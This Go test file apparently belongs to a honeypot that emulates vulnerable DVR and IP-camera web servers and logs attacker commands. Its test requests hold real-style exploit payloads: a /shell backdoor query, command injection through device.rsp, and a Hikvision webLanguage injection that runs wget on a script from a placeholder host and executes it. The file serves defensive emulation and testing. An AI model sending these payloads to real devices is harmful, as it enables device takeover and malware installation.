package uchttpd

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
)

func TestUcHttpdResponses(t *testing.T) {
	app := App{}

	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	resp := app.Respond(req, nil, nil)
	if resp.Status != http.StatusOK || resp.Header.Get("Server") != serverHeader {
		t.Fatalf("GET / => status=%d server=%q", resp.Status, resp.Header.Get("Server"))
	}
	if !strings.Contains(string(resp.Body), "NETSurveillance WEB") {
		t.Errorf("GET / body missing NETSurveillance WEB: %q", string(resp.Body))
	}

	var gotMethod, gotUser, gotCmd string
	run := func(method, user, cmd string) (string, string) {
		gotMethod, gotUser, gotCmd = method, user, cmd
		return "uid=0(root)\n", ""
	}
	shellReq := httptest.NewRequest(http.MethodGet, "/shell?id", http.NoBody)
	shellResp := app.Respond(shellReq, nil, run)
	if shellResp.Status != http.StatusOK || !strings.Contains(string(shellResp.Body), "uid=0(root)") {
		t.Fatalf("GET /shell?id => status=%d body=%q", shellResp.Status, string(shellResp.Body))
	}
	if gotMethod != "hisilicon-dvr-shell" || gotUser != "root" || gotCmd != "id" {
		t.Errorf("runner got (%q, %q, %q)", gotMethod, gotUser, gotCmd)
	}

	devReq := httptest.NewRequest(http.MethodGet, "/device.rsp?opt=user&cmd=list", http.NoBody)
	devResp := app.Respond(devReq, nil, run)
	if devResp.Status != http.StatusOK || !strings.Contains(string(devResp.Body), `"uid":"admin"`) {
		t.Errorf("GET /device.rsp => status=%d body=%q", devResp.Status, string(devResp.Body))
	}

	rceCmd := `A=$(uname -m);case "$A" in i?86) F=i586;;esac;echo RUPYOK`
	rceReq := httptest.NewRequest(http.MethodGet, "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc="+url.QueryEscape(rceCmd), http.NoBody)
	rceResp := app.Respond(rceReq, nil, run)
	if rceResp.Status != http.StatusOK || !strings.Contains(string(rceResp.Body), "uid=0(root)") {
		t.Errorf("GET /device.rsp mdc => status=%d body=%q", rceResp.Status, string(rceResp.Body))
	}
	if gotMethod != "uchttpd-device-rce" || gotUser != "root" || gotCmd != rceCmd {
		t.Errorf("device.rsp rce runner got (%q, %q, %q), want (%q, %q, %q)", gotMethod, gotUser, gotCmd, "uchttpd-device-rce", "root", rceCmd)
	}

	// Raw semicolons in the query string must also survive (url.ParseQuery would drop them).
	rawCmd := "cd+/tmp;echo+RUPYOK"
	rawReq := httptest.NewRequest(http.MethodGet, "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc="+rawCmd, http.NoBody)
	app.Respond(rawReq, nil, run)
	if gotMethod != "uchttpd-device-rce" || gotUser != "root" || gotCmd != "cd /tmp;echo RUPYOK" {
		t.Errorf("device.rsp raw semicolon runner got (%q, %q, %q)", gotMethod, gotUser, gotCmd)
	}

	cgiReq := httptest.NewRequest(http.MethodGet, "/cgi-bin/hi3510/param.cgi", http.NoBody)
	cgiResp := app.Respond(cgiReq, nil, run)
	if cgiResp.Status != http.StatusOK || !strings.Contains(string(cgiResp.Body), "HI3520D") {
		t.Errorf("GET /cgi-bin/hi3510/param.cgi => status=%d body=%q", cgiResp.Status, string(cgiResp.Body))
	}

	hikBody := `<?xml version="1.0" encoding="UTF-8"?><language>$(cd /tmp;wget http://198.51.100.2:8000/p.sh -O p.sh;sh p.sh)</language>`
	hikReq := httptest.NewRequest(http.MethodPut, "/SDK/webLanguage", strings.NewReader(hikBody))
	hikResp := app.Respond(hikReq, []byte(hikBody), run)
	if hikResp.Status != http.StatusOK || !strings.Contains(string(hikResp.Body), "<statusString>OK</statusString>") {
		t.Errorf("PUT /SDK/webLanguage => status=%d body=%q", hikResp.Status, string(hikResp.Body))
	}
	if gotMethod != "hikvision-weblanguage" || gotUser != "root" || gotCmd != "cd /tmp;wget http://198.51.100.2:8000/p.sh -O p.sh;sh p.sh" {
		t.Errorf("hikvision runner got (%q, %q, %q)", gotMethod, gotUser, gotCmd)
	}
}
